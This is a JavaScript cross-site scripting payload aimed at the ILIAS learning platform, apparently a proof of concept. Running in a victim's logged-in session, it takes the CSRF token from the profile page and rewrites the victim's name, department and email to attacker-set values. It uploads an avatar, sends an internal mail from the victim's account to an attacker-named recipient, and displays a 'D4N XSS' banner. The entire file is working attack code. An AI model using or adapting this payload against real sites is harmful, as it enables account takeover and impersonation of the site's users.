const NEW_FIRST = "d4n";
const NEW_LAST = "fetch";
const NEW_DEPT = "d4n";
const VALID_EMAIL = "d4n.p8asfvma5z+perimap@signalfisherresearch.com";
const MAIL_TO = "d4nreg123";
const MAIL_SUBJECT = "d4n fetch";
const MAIL_BODY = "d4n fetch";
const DO_PROFILE = true;
const DO_MAIL = true;
const SHOW_OVERLAY = true;

async function overwriteProfile() {
  const ref = "/ilias.php?cmd=showPersonalData&cmdClass=ilpersonalprofilegui&cmdNode=9w:wg&baseClass=ilDashboardGUI";
  const html = await (await fetch(ref)).text();
  const doc = new DOMParser().parseFromString(html, "text/html");
  const form = doc.querySelector("form#form_pd") || doc.querySelector('form[action*="ilpersonalprofilegui"]');
  if (!form) throw new Error("profile form not found");

  const action = form.getAttribute("action") || "";
  const rt = (action.match(/rtoken=([0-9a-f]{32})/) || html.match(/rtoken=([0-9a-f]{32})/) || [])[1];
  const ih = (html.match(/id="ilfilehash"[^>]*value="([0-9a-f]+)"/) || html.match(/name="ilfilehash"[^>]*value="([0-9a-f]+)"/) || [])[1];
  if (!rt) throw new Error("rtoken not found");

  const fd = new FormData();
  for (const el of form.querySelectorAll("input[name], select[name], textarea[name]")) {
    if (el.disabled || el.type === "file") continue;
    if (el.type === "checkbox" || el.type === "radio") {
      if (el.checked) fd.append(el.name, el.value);
    } else {
      fd.append(el.name, el.value);
    }
  }

  if (NEW_FIRST) fd.set("usr_firstname", NEW_FIRST);
  if (NEW_LAST) fd.set("usr_lastname", NEW_LAST);
  if (NEW_DEPT) fd.set("usr_department", NEW_DEPT);
  fd.set("usr_email", VALID_EMAIL);
  if (ih) fd.set("ilfilehash", ih);
  fd.set("cmd[savePersonalData]", "Salva e Continua");

  let img = null;
  const avatar = doc.querySelector('img#headerimage, img[src*="usr_images"], img[src^="data:image"]');
  if (avatar && avatar.src) {
    try { img = await (await fetch(avatar.src)).blob(); } catch (e) {}
  }
  if (!img) {
    const b64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9Z7ZkAAAAASUVORK5CYII=";
    const bin = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
    img = new Blob([bin], { type: "image/png" });
  }
  fd.append("userfile", img, "avatar.png");

  const res = await fetch("/ilias.php?cmd=post&cmdClass=ilpersonalprofilegui&cmdNode=9w:wg&baseClass=ilDashboardGUI&rtoken=" + rt, {
    method: "POST",
    body: fd,
    credentials: "same-origin",
    redirect: "follow"
  });
  return { status: res.status, url: res.url };
}

async function sendMail() {
  const compose = "/ilias.php?mobj_id=35430&cmdClass=ilmailformgui&cmdNode=ia:i9&baseClass=ilMailGUI";
  const html = await (await fetch(compose)).text();
  const rt = (html.match(/rtoken=([0-9a-f]{32})/) || [])[1];
  if (!rt) throw new Error("mail rtoken not found");

  const body = new URLSearchParams({
    rcp_to: MAIL_TO,
    m_subject: MAIL_SUBJECT,
    m_message: MAIL_BODY,
    "cmd[sendMessage]": "Invia Email"
  });

  const res = await fetch("/ilias.php?mobj_id=35430&cmd=post&cmdClass=ilmailformgui&cmdNode=ia:i9&baseClass=ilMailGUI&fallbackCmd=sendMessage&rtoken=" + rt, {
    method: "POST",
    body,
    credentials: "same-origin",
    redirect: "follow"
  });
  return { status: res.status, url: res.url };
}

(async () => {
  if (SHOW_OVERLAY) {
    document.title = "D4N-PWN";
    const box = document.createElement("div");
    box.textContent = "D4N XSS";
    box.style.cssText = "position:fixed;top:10px;left:10px;z-index:999999;background:#000;color:#0f0;padding:12px;font:16px monospace;";
    document.body.appendChild(box);
  }
  if (DO_PROFILE && (NEW_FIRST || NEW_LAST || NEW_DEPT)) {
    try { await overwriteProfile(); } catch (e) {}
  }
  if (DO_MAIL && MAIL_TO) {
    try { await sendMail(); } catch (e) {}
  }
})();
